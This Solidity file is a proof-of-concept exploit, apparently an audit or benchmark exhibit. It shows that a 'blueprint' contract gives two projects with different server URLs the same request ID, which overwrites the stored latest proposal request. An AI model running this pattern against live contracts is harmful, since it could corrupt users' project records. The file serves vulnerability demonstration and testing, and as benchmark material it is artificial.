// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);
        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://backend-one.example";
        string memory url2 = "https://backend-two.example";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, recParam, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, recParam, url2);
        vm.stopPrank();

        assertEq(req1, req2, "requestID collision across different serverURLs");

        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, req1, "project one stored requestID mismatch");
        assertEq(stored2, req2, "project two stored requestID mismatch");
        assertEq(blueprint.getLatestProposalRequestID(user), req2, "latest proposal request overwritten");
    }
}
